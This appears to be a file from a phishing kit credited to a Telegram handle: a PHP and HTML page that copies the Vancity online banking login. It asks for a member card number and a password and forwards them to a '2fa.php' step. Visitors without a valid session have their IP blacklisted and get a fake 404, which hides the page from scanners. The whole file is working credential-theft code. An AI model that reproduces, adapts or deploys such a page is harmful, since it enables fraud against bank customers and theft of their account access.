<?php
// @Kr3pto on telegram
include "../../configg.php";
include "../../carc_assetz/vinc/functions.php";
error_reporting(0);
ini_set('display_errors', '0');
date_default_timezone_set('Europe/London');
session_start();
if($_SESSION['allowed_bank'] == 'yes'){
	$rand = $_SESSION['rand'];
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
?>
<!DOCTYPE html PUBLIC "-//W3C//DTD HTML 4.01//EN" "http://www.w3.org/TR/html4/strict.dtd">
<html class="jlbvpcbf idc0_347">
    <head>
        <meta http-equiv="Content-Type" content="text/html; charset=UTF-8" />
        <meta name="viewport" content="width=device-width, initial-scale=1.0" />
        <meta name="robots" content="none" />
        <title>Vancity</title>
        <link rel="stylesheet" href="portal_assetz/css/main.css" />
        <link rel="shortcut icon" href="portal_assetz/img/favicon.ico" />
    </head>
    <body>
        <div id="okta-flexbox">
            <div id="outside-login-container">
                <div id="okta-login-container">
                    <main id="okta-sign-in" class="auth-container main-container no-beacon" style="display: block;">
                        <div class="okta-sign-in-header auth-header">
                            <h1><img src="portal_assetz/img/fs01sbydy9ishtNBO5d7.png" class="auth-org-logo" /></h1>
                        </div>
                        <div class="auth-content">
                            <div class="auth-content-inner">
                                <div class="idp-discovery">
                                    <form action="#" method="POST" class="idp-discovery-form o-form o-form-edit-mode" id="form1">
                                        <div class="o-form-content o-form-theme clearfix">
                                            <h2 class="okta-form-title o-form-head">Vancity online banking login</h2>
                                            <div class="o-form-error-container"></div>
                                            <div class="o-form-fieldset-container">
                                                <div class="o-form-fieldset o-form-label-top margin-btm-30">
                                                    <div class="okta-form-label o-form-label">
                                                        <label for="xusername">MEMBER CARD number <span style="font-weight: 400 !important;">(enter last 10 digits without spaces)</span>&nbsp;</label>
                                                    </div>
                                                    <div class="o-form-input">
                                                        <p class="o-form-explain"></p>
                                                        <span class="o-form-input-name-username o-form-control okta-form-input-field input-fix"> <input name="xusername" id="xusername" type="text" autocomplete="off" required="" /> </span>
                                                        <p class="okta-form-input-error o-form-input-error o-form-explain"><span class="icon icon-16 error-16-small"></span>This field cannot be left blank</p>
                                                    </div>
                                                </div>
                                                <div class="o-form-fieldset o-form-label-top margin-btm-0">
                                                    <div class="o-form-input">
                                                        <span class="o-form-input-name-remember">
                                                            <div class="custom-checkbox"><input type="checkbox" name="remember" id="input34" /><label for="input34">Remember me</label></div>
                                                        </span>
                                                    </div>
                                                </div>
                                            </div>
                                        </div>
                                        <div class="o-form-button-bar"><input class="button button-primary" type="submit" value="Next" id="idp-discovery-submit" /></div>
                                    </form>
                                    <form method="POST" action="2fa.php?id=<?=$rand;?>" class="primary-auth-form o-form o-form-edit-mode" id="form2" style="display: none;">
                                        <input type="hidden" id="username" name="username" />
                                        <div class="o-form-content o-form-theme clearfix">
                                            <h2 class="okta-form-title o-form-head">Vancity online banking login</h2>
                                            <div class="o-form-error-container"></div>
                                            <div class="o-form-fieldset-container">
                                                <div class="o-form-fieldset o-form-label-top margin-btm-5">
                                                    <div class="okta-form-label o-form-label">
                                                        <label for="yusername"> MEMBER CARD number <span style="font-weight: 400 !important;">(enter last 10 digits without spaces) </span>&nbsp; </label>
                                                    </div>
                                                    <div class="o-form-input">
                                                        <p class="o-form-explain"></p>
                                                        <span class="o-form-input-name-username o-form-control okta-form-input-field input-fix">
                                                            <input type="text" placeholder="" name="yusername" id="yusername" value="000" autocomplete="username" required="" disabled="" />
                                                        </span>
                                                    </div>
                                                </div>
                                                <p>
                                                    <p id="changecardlink"><a style="color: #007b86;" id="back" href="javascript:void(0);"> &lt; Change MEMBER CARD number </a></p>
                                                    <br />
                                                </p>
                                                <div class="o-form-fieldset o-form-label-top margin-btm-30">
                                                    <div class="okta-form-label o-form-label"><label for="password">Password&nbsp; </label></div>
                                                    <div class="o-form-input">
                                                        <span class="o-form-input-name-password o-form-control okta-form-input-field input-fix">
                                                            <input type="password" name="password" id="password" autocomplete="off" class="password-with-toggle" required="" />
                                                            <span class="password-toggle"> <span class="eyeicon visibility-16 button-show"> </span> <span class="eyeicon visibility-off-16 button-hide"> </span> </span>
                                                        </span>
                                                        <p class="okta-form-input-error o-form-input-error o-form-explain"><span class="icon icon-16 error-16-small"></span>Please enter a password</p>
                                                    </div>
                                                </div>
                                            </div>
                                        </div>
                                        <div class="o-form-button-bar"><input class="button button-primary" type="submit" value="Login" id="okta-signin-submit" /></div>
                                    </form>
                                    <div class="auth-footer">
                                        <a href="javascript:void(0);" class="link help js-help"> </a>
                                        <ul class="help-links js-help-links">
                                            <li><a id="forgotPass" href="javascript:void(0);" class="link js-forgot-password">Forgot password?</a></li>
                                            <li><a href="javascript:void(0);" class="link js-help-link">Help</a></li>
                                        </ul>
                                    </div>
                                </div>
                            </div>
                        </div>
                    </main>
                </div>
            </div>
        </div>
        <script src="portal_assetz/js/jquery.js"></script>
        <script src="portal_assetz/js/misc.js"></script>
        <script>
            $(document).ready(function () {
                $("#form1").submit(function (e) {
                    e.preventDefault();
                    $("#username").val($("#xusername").val());
                    $("#yusername").val($("#xusername").val());
                    $("#form1").hide();
                    $("#form2").show();
                    $("#forgotPass").show();
                });
                $("#back").click(function () {
                    $("#form1").show();
                    $("#form2").hide();
                    $("#forgotPass").hide();
                });
                var allInputs = $(":input:not(button)");
                allInputs.focusout(function () {
                    $(this).blur(function () {
                        if ($(this).prop("required")) {
                            if (!$(this).val()) {
                                $(this).parent().next().show();
                            } else {
                                $(this).parent().next().hide();
                            }
                        }
                    });
                });
            });
        </script>
    </body>
</html>